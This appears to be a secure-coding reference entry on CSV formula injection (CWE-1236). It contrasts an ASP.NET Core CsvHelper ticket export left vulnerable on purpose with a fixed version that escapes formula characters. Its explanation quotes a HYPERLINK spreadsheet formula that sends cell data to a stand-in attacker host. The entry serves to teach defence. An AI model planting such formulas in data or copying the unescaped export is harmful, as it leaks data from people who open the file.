# CWE-1236
applicability: native
context: ASP.NET Core minimal API + CsvHelper (v30–33)

## Vulnerable
```csharp
app.MapGet("/admin/tickets.csv", async (AppDb db) =>
{
    var tickets = await db.Tickets.OrderBy(t => t.Id)
        .Select(t => new { t.Id, t.CustomerEmail, t.Subject, t.RefundAmount })
        .ToListAsync();

    using var text = new StringWriter();
>>>     using (var csv = new CsvWriter(text, CultureInfo.InvariantCulture))
    {
        csv.WriteRecords(tickets);
    }
    return Results.File(Encoding.UTF8.GetBytes(text.ToString()), "text/csv", "tickets.csv");
}).RequireAuthorization("Admin");
```

## Secure
```csharp
+++ var csvConfig = new CsvConfiguration(CultureInfo.InvariantCulture)
+++ {
+++     InjectionOptions = InjectionOptions.Escape, // ' in front of = @ + - tab CR
+++ };

app.MapGet("/admin/tickets.csv", async (AppDb db) =>
{
    var tickets = await db.Tickets.OrderBy(t => t.Id)
        .Select(t => new { t.Id, t.CustomerEmail, t.Subject, t.RefundAmount })
        .ToListAsync();

    using var text = new StringWriter();
+++     using (var csv = new CsvWriter(text, csvConfig))
    {
        csv.WriteRecords(tickets);
    }
    return Results.File(Encoding.UTF8.GetBytes(text.ToString()), "text/csv", "tickets.csv");
}).RequireAuthorization("Admin");
```

## Why
CsvHelper's injection protection is off by default (`InjectionOptions.None`), so the ticket subject a customer typed, for example `=HYPERLINK("https://evil.example/?d="&B2&B3,"Open")`, is written as it is. It becomes a working formula on the admin's computer as soon as they open the export.

## Fix
`InjectionOptions.Escape` makes CsvHelper put `'` in front of any field that starts with one of its `InjectionCharacters` (`=`, `@`, `+`, `-`, tab and CR by default) and quote it, so the spreadsheet shows it as text. In CsvHelper 34 the same setting is `Injection = CsvInjection.Escape` on `CsvWriterOptions`, and it leaves numbers alone, so negative amounts stay numeric.
